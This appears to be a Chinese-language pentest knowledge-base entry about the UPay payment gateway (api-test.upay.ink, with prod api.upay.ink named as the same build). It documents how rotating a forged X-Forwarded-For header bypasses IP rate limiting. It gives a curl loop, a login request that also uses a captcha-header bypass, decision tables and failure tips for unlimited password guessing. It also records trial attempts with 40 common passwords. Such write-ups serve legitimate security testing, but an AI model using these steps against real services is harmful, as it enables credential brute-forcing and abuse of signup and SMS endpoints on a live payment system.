# UPay 支付网关以可伪造 X-Forwarded-For 作为 IP 限流桶键：换头即绕过全站软限流（204 空体 → 200 业务层）

## 一句话结论
api-test.upay.ink（及同构 prod api.upay.ink）的应用层 IP 限流把 `X-Forwarded-For` 原样当桶键：桶满时返回 **204/0B（软限流，不是 WAF/下线）**，只要每发换一个 XFF 就重新拿到满桶，`/v1/api/open/*` 全族（含登录）恢复 200。登录面因此从「204 空体」变成「进入凭据比对层」，可无上限尝试口令。

## 前置条件
- 零账号 / 零 Cookie / 零 Token
- 能直连 `https://api-test.upay.ink`；必须 `curl -sk --noproxy '*'`（走平台代理会改写/不录制，且换出口 IP 会自然重置桶，混淆结论）
- 已知该站把「满桶」表达为 **204 + 0 字节 + 无 body**（与 Cloudflare 1020/403 不同）
- 登录面还需 `X-Captcha-Result: <任意非空>` 过验证码头门（该验证码头绕过是既有条目 kb#29072，本条只讲限流）

## 复现步骤
### 0) 建立满桶基线（关键）
对同一路径不带 XFF 连发，直到响应从 200 变为 204/0B：
```bash
for i in $(seq 1 30); do
  curl -sS -k --noproxy '*' -o /dev/null -w "$i %{http_code} %{size_download}\n" \
    "https://api-test.upay.ink/v1/api/open/systemconfig/list"
done
```
期望：前若干发 `200/146B`（`X-Result-Code: 1`），随后稳定 `204/0B`。

### 1) A/B 交错：只换 XFF
- A 组（不带 XFF）：`204 / 0B`
- B 组（带 `X-Forwarded-For: 10.0.0.1`）：`200 / 146B / X-Result-Code: 1`
- 再 A：`204`；再 B 换 `10.0.0.2`：`200`

连续交错 ≥3 轮，时间窗内只改这一个头 → 排除「等一会儿自然恢复」。

### 2) 登录面复现
```http
POST /v1/api/open/auth/login HTTP/1.1
Host: api-test.upay.ink
Content-Type: application/json
X-Captcha-Result: <任意非空>
X-Forwarded-For: <每发换一个，如 10.0.1.<n>>

{"email":"<不存在或自建邮箱>","password":"<错误口令>"}
```
- 不带 XFF（满桶态）：`204 / 0B`
- 带轮换 XFF：`200 / 115B / {"code":"20010","message":"Invalid credentials"}`

判据：204→200 且 body 从空变为凭据错误信封，说明请求已穿过限流层进入凭据比对层，而不是被限流「假装成功」。

## 判据速查
| 观测 | 结论 |
|---|---|
| 204 / 0B（无 body、无 WAF 页） | 软限流满桶，不是接口下线/403 |
| 带任意 XFF 立即 200/146B + `X-Result-Code: 1` | XFF 是桶键，且值可伪造 |
| A/B 交错 204/200 秒级切换 | 排除时间自然恢复 |
| 登录 204→200 + `code:20010`「Invalid credentials」 | 口令尝试进入凭据比对层 |
| 固定同一 XFF 连发又回 204 | 桶按单个 XFF 值计，不是「有 XFF 就放行」 |

## 影响与边界
- 影响：IP 级软限流对所有 `/v1/api/open/*` 失效；登录口令尝试、注册/发信/找回等频控均可无限切桶。40 条常见口令尝试零命中、**未演示账号接管**；实际风险取决于口令强度与其它门（验证码头、账号锁定、SMS 码）。
- **只验证了 `X-Forwarded-For`**；未测 `X-Real-IP` / `Forwarded` / `CF-Connecting-IP`，不要外推。
- 204 是应用层软限流语义，不代表目标不可用；把它当「封板」会漏掉整条利用面。

## 失败常见原因
1. **一上来就打登录** → 若桶没满，全部 200，看不出差异；必须先建立 204 基线。
2. **用代理池换出口** → 出口 IP 变了，桶自然重置，误判「XFF 有效」；必须固定出口、只变 XFF。
3. **把 204 当 WAF/下线** → 204 无 body 且路径可复现，是应用层满桶。
4. **登录不带 `X-Captcha-Result`** → 先被验证码门拦（10005/113B），到不了限流/凭据层。
5. **换 XFF 后仍 204** → 可能桶键是 XFF 的某一段/组合，或该路径另有独立限流；逐路径重测。

## 证据落盘
`/root/artex/data/tasks/243/i144444/{exp.sh,ab_results.tsv,login_xff.sh,login_results.tsv,h_*/b_*/lb_*/nb*}`